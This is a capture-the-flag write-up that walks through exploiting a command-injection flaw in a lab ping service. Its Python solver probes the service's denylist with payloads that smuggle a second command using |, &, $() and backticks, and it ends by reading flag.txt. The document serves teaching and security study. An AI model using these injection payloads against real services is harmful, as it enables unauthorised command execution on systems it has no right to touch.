# Gatekeeper (Command Injection)

**Event:** UNIT7000 CTF | **Category:** Hacking a server | **Difficulty:** Medium | **Date solved:** 29 Nov 2026

---

### In plain English
A server offered a tool that pinged other computers for you. It tried to block dangerous input, but it forgot a couple of ways to sneak in an extra command, so I could make the server run a command of my own and read a private file. The lesson: blocking a short list of known-bad inputs is not real protection.

> A **flag** is the secret code word hidden in each challenge. Finding it proves the challenge was solved.

### The detailed walkthrough
The rest of this page is the step-by-step version, with the commands I used.

---

### Challenge Description
A lab machine ("Boot2Root" / Machine) exposing a diagnostics console.

```text
Gatekeeper
A diagnostics console that pings any host you name.
Fort Pilar's gate runs a small diagnostics console on TCP port 1337. It can ping any
host. A filter blocks the obvious tricks. Start the machine, connect with
nc <machine-ip> 1337, and read flag.txt in the service's home folder.

target ip 172.30.0.2
```

I reached it over the event's private lab network.

---

### Reconnaissance
1. Connected over the VPN and confirmed the route to the target before touching it:
   ```bash
   ip a show tun0
   ip route | grep tun0
   # 10.77.0.0/16 dev tun0 ... src 10.77.0.7
   # 172.30.0.0/16 via 10.77.0.1 dev tun0   <- route to target exists
   ```
2. Confirmed the port and connected:
   ```bash
   nc -vz -w 5 172.30.0.2 1337     # (UNKNOWN) [172.30.0.2] 1337 (?) open
   nc 172.30.0.2 1337
   ```
3. The service is a menu that shells out to the real `ping` binary:
   ```text
   FORT PILAR GATEKEEPER v1.7
    1) ping a host   2) show uptime   3) quit
   > 1
   host: 127.0.0.1
   PING 127.0.0.1 (127.0.0.1): 56 data bytes
   64 bytes from 127.0.0.1: seq=0 ttl=42 time=0.447 ms
   ```

**The anomaly:** real `ping` output means my input is concatenated into a shell command, a classic OS command-injection surface. The "filter blocks the obvious tricks" line said it's a blacklist, so I just needed a separator it forgot.

---

### Exploitation
1. Confirmed the filter blocks `;`:
   ```text
   host: 127.0.0.1;id
   Blocked by the gatekeeper filter.
   ```
2. Each ping is one-shot through the menu, so I scripted the filter mapping instead of testing by hand (see `gatekeeper/solve.py`). It navigates the menu, sends one payload, and classifies the response. Results:

   | Payload | Separator | Result |
   |---|---|---|
   | `127.0.0.1` | N/A | baseline ping |
   | `127.0.0.1;id` | `;` | **Blocked** |
   | `127.0.0.1&&id` | `&&` | **Blocked** |
   | `127.0.0.1\|id` | `\|` | **HIT** → `uid=1000(gate) gid=1000(gate) groups=1000(gate)` |
   | `127.0.0.1&id` | `&` | **HIT** → `uid=1000(gate)...` |

3. The blacklist only covers `;` and `&&`. The **pipe `|`** (and single `&`) walk straight through, piping my command into the same shell as user `gate`.
4. Read the flag:
   ```text
   host: 127.0.0.1|cat flag.txt
   U7{shells_hide_in_strings_23cce00fc7}
   ```

---

### Pivots & Dead Ends
- **Tried:** mapping the filter by hand through the menu → **Result:** painfully slow (reconnect → `1` → host → read, each attempt) → **Why it failed:** the menu is one-shot per ping → **Pivot to:** a Python socket script that drives the menu and classifies each payload.
- **Tried:** `;` and `&&` as separators → **Result:** both "Blocked by the gatekeeper filter." → **What it taught me:** the filter is a denylist of a couple of chars, so an unlisted metacharacter would slip through → **Pivot to:** test `|`, `&`, `$()`, backticks. The pipe hit.

---

### Solver Script
Filter-mapping prober. Path: `gatekeeper/solve.py`

```python
import socket, time

HOST, PORT = "172.30.0.2", 1337

def probe(host_payload, settle=1.2):
    s = socket.create_connection((HOST, PORT), timeout=6); s.settimeout(2.5)
    def drain():
        out = b""
        try:
            while True:
                c = s.recv(4096)
                if not c: break
                out += c
        except socket.timeout:
            pass
        return out.decode(errors="replace")
    try:
        drain()                 # banner + menu
        s.sendall(b"1\n")       # choose "ping a host"
        time.sleep(0.3); drain()
        s.sendall(host_payload.encode() + b"\n")
        time.sleep(settle)
        return drain()
    finally:
        s.close()

tests = [
    ("baseline", "127.0.0.1"),
    ("semicolon","127.0.0.1;id"),
    ("pipe",     "127.0.0.1|id"),
    ("amp",      "127.0.0.1&id"),
    ("and",      "127.0.0.1&&id"),
    ("subshell", "127.0.0.1$(id)"),
    ("backtick", "127.0.0.1`id`"),
]
for name, p in tests:
    out = probe(p)
    blocked = "Blocked by the gatekeeper" in out
    hit = "uid=" in out
    tag = "HIT " if hit else ("BLK " if blocked else "    ")
    first = " | ".join(l for l in out.splitlines() if l.strip())[:160]
    print("[%s] %-10s -> %r" % (tag, name, first))
```

Final read (manual): at the `host:` prompt, `127.0.0.1|cat flag.txt`.

---

### Flag
`U7{shells_hide_in_strings_23cce00fc7}`

---

### Tools Used
- `openvpn`: connect to the UNIT7000 lab network
- `nc` (netcat): reach and interact with the TCP service
- Python (`socket`): automate the menu + filter-mapping
- `ip`: verify tunnel interface and route to the target

---

### Key Takeaways
- When a service filters command injection, enumerate the **full** set of shell metacharacters. A denylist that misses `|`, `&`, newline or `$()` is game over.
- Script the probe early when the interface is one-shot/menu-driven; hand-testing a blacklist is too slow and error-prone.
